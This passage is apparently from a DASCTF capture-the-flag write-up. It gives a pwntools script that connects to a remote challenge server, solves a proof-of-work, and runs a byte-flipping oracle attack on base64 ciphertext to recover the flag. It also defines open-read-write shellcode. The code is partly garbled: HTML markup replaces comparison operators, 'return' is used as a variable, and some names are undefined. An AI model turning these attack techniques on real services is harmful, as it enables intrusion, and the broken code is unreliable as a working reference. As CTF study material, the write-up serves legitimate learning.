rl = lambda data: io.recvuntil(data)
re = lambda data: io.recv(data)
sa = lambda data, content: io.sendafter(data,content)
dbg = lambda    : gdb.attach(io)
bk = lambda : (dbg(),pause())
inter = lambda: io.interactive()
l64 = lambda    :u64(io.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
h64=lambda     :u64(io.recv(6).ljust(8,b'\x00'))
add=0
orw_shellcode = asm(shellcraft.open('flag') + shellcraft.read(3, add, 0x30) + shellcraft.write(1,add, 0x30))
def dbg(c = 0):
    if(c):
        gdb.attach(io, c)
        pause()
    else:
        gdb.attach(io)
        pause()
#---------------------------------------------------------
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
#libc=ELF("/home/ly/tools/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/libc-2.23.so")
#libc=ELF("/home/ly/tools/glibc-all-in-one/libs/2.27-3ubuntu1_amd64/libc-2.27.so")
filename = "./pwn"
#io = process(filename)
io =remote("1.14.108.193","31132")
elf = ELF(filename)
#---------------------------------------------------------
strings = "DASCTF{}0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
def calculate_combination(n, k):
    if k < 0 or k > n:
        return 0
    if k <span style="font-weight: bold;" class="mark"> 0 or k </span> n:
        return 1
    k = min(k, n - k)
    result = 1
    for i in range(k):
        result = result * (n - i) // (i + 1)
    return result
flag = ""
n = u32(rl("s : ").strip().split(b' ')[-1])
rl("hash:")
sl(str(sha256(str(calculate_combination(n+13, 14)).encode()).hexdigest()))
#过proof
rl(b"it\n")
sl(b"1")
a = rl('\'').decode().split('\'')[0][-32:]
#lg(a)
after64 = b64decode(a)
for index in range(0, 42):
    if index <span style="font-weight: bold;" class="mark"> 16 or index </span> 32:
        continue
    for i in strings:
        rl("t\n")
        sl(b"2")
        tmp_char = chr(after64[index] ^ ord(i) ^ 2)
        modified_tmp = after64[:index] + tmp_char.encode('latin1') + after64[index+1:]
        sl(modified_tmp)
        rl("Dec")
        return = sh.recvuntil("\n").decode().splitlines()[1]
        if "faild" not in return: #失败就继续
             continue
        print("[+]",a)
        flag += i
        break
print(flag)
```

![image-20240131141132152](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202402021020001.png)

​

得到flag

DASCTF{771128198258295514986624D2445186}

d用数字替换
